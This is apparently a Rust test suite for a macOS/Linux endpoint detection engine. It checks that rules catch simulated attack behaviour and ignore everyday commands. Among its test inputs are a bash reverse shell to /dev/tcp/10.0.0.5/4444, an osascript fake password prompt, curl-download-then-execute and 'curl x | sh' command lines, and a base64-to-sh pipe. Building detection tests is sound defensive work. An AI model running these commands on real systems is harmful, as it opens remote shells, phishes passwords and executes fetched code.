use std::path::Path;

use chrono::{DateTime, Utc};
use nightjar_detect::{Alert, Engine, Lineage, ProcInfo};
use nightjar_proto::{Body, Event, ProcKey, Process, Signing};

fn engine() -> Engine {
    Engine::load_dir(&Path::new(env!("CARGO_MANIFEST_DIR")).join("../../rules/macos")).unwrap()
}

fn p(pid: i32, ver: u64, path: &str, parent: Option<&Process>) -> Process {
    Process {
        key: ProcKey::new(pid, ver),
        pid,
        ppid: parent.map(|x| x.pid).unwrap_or(1),
        parent: parent.map(|x| x.key.clone()),
        responsible: None,
        path: path.into(),
        uid: 501,
        euid: 501,
        start_time: None,
        tty: None,
        signing: Signing {
            signing_id: Some(path.rsplit('/').next().unwrap().into()),
            team_id: None,
            platform_binary: path.starts_with("/usr/") || path.starts_with("/bin/") || path.starts_with("/System/"),
            cdhash: Some("ab".into()),
            adhoc: false,
        },
    }
}

struct Feed {
    eng: Engine,
    t: i64,
    id: i64,
    pid: i32,
    alerts: Vec<Alert>,
}

impl Feed {
    fn new() -> Self {
        Self { eng: engine(), t: 1_766_000_000, id: 0, pid: 1000, alerts: vec![] }
    }
    fn send(&mut self, actor: &Process, body: Body) -> Vec<Alert> {
        self.send_with(actor, body, &())
    }
    fn send_with(&mut self, actor: &Process, body: Body, l: &dyn Lineage) -> Vec<Alert> {
        self.t += 1;
        self.id += 1;
        let ev = Event {
            host: "mac".into(),
            seq: self.id as u64,
            time: DateTime::<Utc>::from_timestamp(self.t, 0).unwrap(),
            actor: actor.clone(),
            body,
        };
        let a = self.eng.evaluate(&ev, self.id, l);
        self.alerts.extend(a.clone());
        a
    }
    fn run(&mut self, parent: &Process, path: &str, args: &[&str]) -> (Process, Vec<Alert>) {
        self.pid += 1;
        let fork = p(self.pid, 1, &parent.path, Some(parent));
        self.send(parent, Body::Fork { child: fork.clone() });
        let img = p(self.pid, 2, path, Some(parent));
        let a = self.send(
            &fork,
            Body::Exec {
                target: img.clone(),
                args: args.iter().map(|s| s.to_string()).collect(),
                cwd: Some("/tmp".into()),
                script: None,
            },
        );
        (img, a)
    }
    fn ids(&self) -> Vec<&str> {
        self.alerts.iter().map(|a| a.rule.as_str()).collect()
    }
}

fn shell() -> Process {
    let term = p(400, 1, "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal", None);
    p(500, 2, "/bin/zsh", Some(&term))
}

#[test]
fn rule_pack_loads_with_unique_ids() {
    let e = engine();
    assert!(e.rules().len() >= 26, "{}", e.rules().len());
    for r in e.rules() {
        assert!(r.techniques.iter().all(|t| t.starts_with('T')), "{} has a bad technique id", r.id);
        assert!(!r.description.trim().is_empty() && !r.false_positives.is_empty(), "{} needs a description and false positives", r.id);
    }
}

#[test]
fn everyday_commands_raise_nothing() {
    let mut f = Feed::new();
    let sh = shell();
    for (path, args) in [
        ("/bin/ls", vec!["ls", "-la"]),
        ("/usr/bin/git", vec!["git", "status"]),
        ("/usr/bin/security", vec!["security", "find-certificate", "-a"]),
        ("/usr/bin/xattr", vec!["xattr", "-l", "file"]),
        ("/usr/bin/osascript", vec!["osascript", "-e", "display notification \"done\""]),
        ("/usr/bin/curl", vec!["curl", "-s", "https://example.com"]),
        ("/usr/bin/zip", vec!["zip", "-r", "out.zip", "src"]),
    ] {
        f.run(&sh, path, &args);
    }
    assert!(f.alerts.is_empty(), "{:?}", f.ids());
}

#[test]
fn fake_password_dialog_is_caught_with_its_parent() {
    let mut f = Feed::new();
    let (_, a) = f.run(
        &shell(),
        "/usr/bin/osascript",
        &["osascript", "-e", "display dialog \"macOS needs your password\" default answer \"\" with hidden answer"],
    );
    assert_eq!(a.len(), 1);
    assert_eq!(a[0].rule, "osascript-password-prompt");
    assert!(a[0].summary.starts_with("zsh ran osascript"), "{}", a[0].summary);
    assert_eq!(a[0].techniques, vec!["T1056.002"]);
}

#[test]
fn download_then_execute_links_private_tmp_to_relative_arg() {
    let mut f = Feed::new();
    let sh = shell();
    let (curl, _) = f.run(&sh, "/usr/bin/curl", &["curl", "-o", "stage.sh", "http://x.invalid/s"]);
    f.send(&curl, Body::FileCreate { path: "/private/tmp/stage.sh".into() });
    let (_, unrelated) = f.run(&sh, "/bin/sh", &["sh", "./other.sh"]);
    assert!(unrelated.is_empty());
    let (_, a) = f.run(&sh, "/bin/sh", &["sh", "./stage.sh"]);
    assert_eq!(a.iter().map(|a| a.rule.as_str()).collect::<Vec<_>>(), vec!["download-then-execute"]);
    assert_eq!(a[0].events.len(), 2, "the alert points at both the write and the exec");
}

#[test]
fn sequence_expires_after_its_window() {
    let mut f = Feed::new();
    let sh = shell();
    let (curl, _) = f.run(&sh, "/usr/bin/curl", &["curl", "-O", "http://x.invalid/s"]);
    f.send(&curl, Body::FileCreate { path: "/private/tmp/late.sh".into() });
    f.t += 11 * 60;
    let (_, a) = f.run(&sh, "/bin/sh", &["sh", "/tmp/late.sh"]);
    assert!(a.is_empty());
}

#[test]
fn mass_rename_fires_once_at_threshold() {
    let mut f = Feed::new();
    let (bad, _) = f.run(&shell(), "/Users/Shared/.locker", &["locker"]);
    let mut fired = 0;
    for i in 0..39 {
        f.t -= 1;
        fired += f
            .send(
                &bad,
                Body::FileRename { from: format!("/Users/u/Documents/f{i}.docx"), to: format!("/Users/u/Documents/f{i}.docx.locked") },
            )
            .len();
    }
    assert_eq!(fired, 0, "39 renames are below the threshold");
    let a = f.send(
        &bad,
        Body::FileRename { from: "/Users/u/Documents/last.docx".into(), to: "/Users/u/Documents/last.docx.locked".into() },
    );
    assert_eq!(a.len(), 1);
    assert_eq!(a[0].rule, "mass-file-rename");
    assert_eq!(a[0].events.len(), 40);
}

#[test]
fn discovery_burst_needs_distinct_tools_under_one_parent() {
    let mut f = Feed::new();
    let sh = shell();
    for _ in 0..8 {
        f.run(&sh, "/usr/bin/whoami", &["whoami"]);
    }
    assert!(f.alerts.is_empty(), "the same tool repeated is not a survey");
    for t in ["id", "uname", "sw_vers", "ifconfig", "csrutil"] {
        f.run(&sh, &format!("/usr/bin/{t}"), &[t]);
    }
    assert_eq!(f.ids(), vec!["host-discovery-burst"]);
}

#[test]
fn single_rules_alert_once_per_process() {
    let mut f = Feed::new();
    let (nc, a) = f.run(&shell(), "/bin/bash", &["bash", "-c", "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1"]);
    assert_eq!(a.len(), 1);
    assert_eq!(a[0].rule, "reverse-shell-command-line");
    assert!(f.send(&nc, Body::Exit { status: 0, signal: None }).is_empty());
}

#[test]
fn tampering_with_the_sensor_is_critical() {
    let mut f = Feed::new();
    let (killer, _) = f.run(&shell(), "/bin/kill", &["kill", "-9", "77"]);
    let agent = p(77, 1, "/usr/local/bin/nightjar-agent", None);
    let a = f.send(&killer, Body::Signal { target: agent, signal: 9 });
    assert_eq!(a.len(), 1);
    assert_eq!(a[0].severity, nightjar_detect::Severity::Critical);
    assert!(a[0].summary.contains("/usr/local/bin/nightjar-agent"));
}

struct Table(Vec<ProcInfo>);
impl Lineage for Table {
    fn lookup(&self, _: &str, key: &str) -> Option<ProcInfo> {
        self.0.iter().find(|p| p.key == key).cloned()
    }
}

#[test]
fn lineage_falls_back_to_the_process_table() {
    let mut f = Feed::new();
    let word = p(300, 4, "/Applications/Microsoft Word.app/Contents/MacOS/Microsoft Word", None);
    let fork = p(301, 1, &word.path, Some(&word));
    let sh = p(301, 2, "/bin/sh", Some(&word));
    let table = Table(vec![ProcInfo::from_process(&word, vec![])]);
    let a = f.send_with(
        &fork,
        Body::Exec { target: sh, args: vec!["sh".into(), "-c".into(), "curl x | sh".into()], cwd: None, script: None },
        &table,
    );
    assert_eq!(a.iter().map(|a| a.rule.as_str()).collect::<Vec<_>>(), vec!["document-app-spawns-shell"]);
    assert!(a[0].summary.starts_with("Microsoft Word started sh"));
}

#[test]
fn create_then_write_of_one_file_gives_one_alert() {
    let mut f = Feed::new();
    let sh = shell();
    let (curl, _) = f.run(&sh, "/usr/bin/curl", &["curl", "-o", "/tmp/x.sh", "http://x.invalid"]);
    f.send(&curl, Body::FileCreate { path: "/private/tmp/x.sh".into() });
    f.send(&curl, Body::FileWrite { path: "/private/tmp/x.sh".into() });
    f.run(&sh, "/bin/sh", &["sh", "/tmp/x.sh"]);
    assert_eq!(f.ids(), vec!["download-then-execute"]);
}

#[test]
fn sh_handing_off_to_bash_is_one_alert() {
    let mut f = Feed::new();
    let cmd = ["sh", "-c", "echo ZWNobwo= | base64 -d | sh"];
    let (sh, _) = f.run(&shell(), "/bin/sh", &cmd);
    let bash = p(sh.pid, 3, "/bin/bash", sh.parent.as_ref().map(|_| &sh));
    f.send(&sh, Body::Exec { target: bash, args: cmd.iter().map(|s| s.to_string()).collect(), cwd: None, script: None });
    assert_eq!(f.ids(), vec!["decoded-payload-to-interpreter"]);
}

#[test]
fn discovery_counts_invoked_names_not_hardlinked_binaries() {
    let mut f = Feed::new();
    let sh = shell();
    for (path, argv0) in [
        ("/usr/bin/whoami", "whoami"),
        ("/usr/bin/whoami", "id"),
        ("/usr/bin/uname", "uname"),
        ("/usr/bin/sw_vers", "sw_vers"),
        ("/sbin/ifconfig", "ifconfig"),
    ] {
        f.run(&sh, path, &[argv0]);
    }
    assert!(f.alerts.is_empty(), "five distinct tools are below the threshold");
    f.run(&sh, "/usr/bin/csrutil", &["csrutil", "status"]);
    assert_eq!(f.ids(), vec!["host-discovery-burst"], "id runs as /usr/bin/whoami on macOS but is its own tool");
}

#[test]
fn spotlight_renaming_in_bulk_is_not_ransomware() {
    let mut f = Feed::new();
    let (mds, _) = f.run(&shell(), "/System/Library/Frameworks/CoreServices.framework/Support/mds_stores", &["mds_stores"]);
    for i in 0..80 {
        f.t -= 1;
        f.send(
            &mds,
            Body::FileRename {
                from: format!("/System/Volumes/Data/.Spotlight-V100/s{i}"),
                to: format!("/System/Volumes/Data/.Spotlight-V100/s{i}.tmp"),
            },
        );
    }
    assert!(f.alerts.is_empty(), "{:?}", f.ids());
}

#[test]
fn rules_only_run_on_their_own_platform() {
    let mut eng = Engine::load_dir(&Path::new(env!("CARGO_MANIFEST_DIR")).join("../../rules")).unwrap();
    let mac = eng.rules().iter().find(|r| r.id == "unsigned-exec-from-temp-or-hidden").unwrap();
    assert_eq!(mac.platforms, ["macos"]);
    assert!(eng.rules().iter().filter(|r| r.platforms == ["linux"]).count() >= 13);

    let sh = shell();
    let mut payload = p(900, 2, "/tmp/.x/payload", Some(&sh));
    payload.signing = Signing::default();
    let run = |eng: &mut Engine, host: &str, id: i64| -> Vec<String> {
        let ev = Event {
            host: host.into(),
            seq: id as u64,
            time: DateTime::<Utc>::from_timestamp(1_766_000_000 + id, 0).unwrap(),
            actor: sh.clone(),
            body: Body::Exec { target: payload.clone(), args: vec!["payload".into()], cwd: Some("/tmp".into()), script: None },
        };
        eng.evaluate(&ev, id, &()).into_iter().map(|a| a.rule).collect()
    };
    eng.set_platform("box", "linux");
    let linux = run(&mut eng, "box", 1);
    assert!(!linux.iter().any(|r| r == "unsigned-exec-from-temp-or-hidden"), "Linux has no signing data: {linux:?}");
    eng.set_platform("mac", "macOS 15.2");
    let mac = run(&mut eng, "mac", 2);
    assert!(mac.iter().any(|r| r == "unsigned-exec-from-temp-or-hidden"), "{mac:?}");
    eng.set_platform("odd", "plan9");
    let unknown = run(&mut eng, "odd", 3);
    assert!(unknown.iter().any(|r| r == "unsigned-exec-from-temp-or-hidden"), "unknown systems get every rule: {unknown:?}");
}
